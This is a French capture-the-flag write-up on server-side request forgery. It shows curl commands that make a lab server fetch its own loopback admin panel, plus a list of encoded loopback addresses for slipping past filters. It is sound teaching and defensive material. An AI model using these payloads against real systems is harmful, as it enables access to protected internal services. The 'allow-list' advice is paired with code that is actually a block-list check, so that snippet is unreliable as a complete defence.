# Le Portier Distrait — SSRF (Facile)

Challenge cible : **http://localhost:5018/**. Pas besoin de connaître un autre service Docker ici
— juste un réflexe à avoir : "127.0.0.1", c'est toujours la machine qui exécute le code.

## Résumé

C'est l'exemple le plus classique et le plus répandu de SSRF : une fonctionnalité qui récupère une
URL fournie par l'utilisateur, côté serveur, sans aucune restriction. L'attaquant la détourne pour
atteindre un service qu'on croyait protégé simplement parce qu'il écoute sur `127.0.0.1` (la
boucle locale) plutôt que sur une adresse publique.

## Sous-types

### SSRF vers un service local (`127.0.0.1`) — ce challenge
Le cas le plus simple : le service cible tourne SUR LA MÊME MACHINE (ou le même conteneur) que
l'application vulnérable. "Protégé" par la seule adresse `127.0.0.1`, il est en réalité totalement
accessible depuis n'importe quel code qui s'exécute sur cette machine — y compris la
fonctionnalité d'aperçu d'URL elle-même.

### SSRF vers un service réseau interne (voir "Le Héraut Naïf")
Variante où la cible est un AUTRE service, sur un AUTRE hôte du réseau interne (ici, un autre
conteneur Docker) — il faut en connaître ou deviner le nom/l'adresse, une étape de reconnaissance
en plus.

## Comment ça marche

```python
url = request.args.get("url")
resp = requests.get(url)   # VULNERABLE: aucune restriction de schéma ni d'hôte
```

Le serveur fait la requête HTTP **lui-même**, avec SES PROPRES droits réseau — qui incluent
toujours, par définition, l'accès à sa propre boucle locale (`127.0.0.1` / `localhost`).

## 1. Usage normal

```bash
curl -s "http://localhost:5018/?url=http://example.com"
```

## 2. Repérer l'indice

```bash
curl -s http://localhost:5018/robots.txt
```

Une entrée `Disallow` pointe vers `http://127.0.0.1:5001/admin` — un panneau d'administration que
quelqu'un préférerait garder discret.

## 3. Exploiter

```bash
curl -s "http://localhost:5018/?url=http://127.0.0.1:5001/admin"
```

Le serveur va chercher cette URL **depuis lui-même** : `127.0.0.1` désigne alors le conteneur qui
exécute l'application vulnérable, pas la machine de l'attaquant. Le panneau d'administration,
pourtant jamais exposé au host (aucun port publié dans `docker-compose.yml` pour ce port-là),
répond — et renvoie le flag.

## 4. Pourquoi "127.0.0.1" n'est jamais une protection

`127.0.0.1` ne signifie pas "privé" ou "sécurisé" — ça signifie uniquement "cette même machine,
quel que soit le code qui pose la question". Un développeur qui fait tourner un service
d'administration sur `127.0.0.1` pour "le garder interne" oublie souvent qu'un SSRF ailleurs dans
la même application réseau (même simplement une fonctionnalité de preview, de webhook, de
génération de PDF, de vérification d'URL...) parle avec les mêmes droits que n'importe quel autre
process de cette machine.

## 5. Variantes d'adresses à tester en vrai (le serveur cible peut filtrer certaines formes)

```
http://127.0.0.1/admin
http://localhost/admin
http://0.0.0.0/admin
http://[::1]/admin                    (IPv6 loopback)
http://0177.0.0.1/admin               (notation octale)
http://2130706433/admin               (127.0.0.1 en entier décimal)
```

Sur ce challenge, aucun filtre n'existe — la forme la plus simple suffit. Garde ces variantes en
tête pour le poste "Le Portier Soupçonneux", où un filtre bloque justement la forme la plus
évidente.

## Défense

- Jamais de confiance dans une adresse réseau pour faire office de contrôle d'accès : un service
  interne doit être protégé par une **authentification réelle** (clé API, mTLS, réseau isolé au
  niveau infrastructure), pas par la simple convention `127.0.0.1`.
- Si une fonctionnalité doit récupérer des URL fournies par l'utilisateur, filtrer en LISTE
  BLANCHE de domaines/IP autorisés, jamais en liste noire :

```python
import ipaddress, socket
from urllib.parse import urlparse

def is_safe_url(url):
    host = urlparse(url).hostname
    try:
        ip = ipaddress.ip_address(socket.gethostbyname(host))
    except Exception:
        return False
    return not (ip.is_private or ip.is_loopback or ip.is_link_local or ip.is_reserved)
```

- Désactiver les redirections automatiques (`allow_redirects=False`) dans le client HTTP du
  serveur, pour empêcher un serveur distant de rediriger la requête vers une cible interne après
  coup.
- Isoler réellement les services d'administration au niveau réseau (pare-feu, réseau Docker
  séparé) plutôt que de compter sur une adresse d'écoute pour faire ce travail.
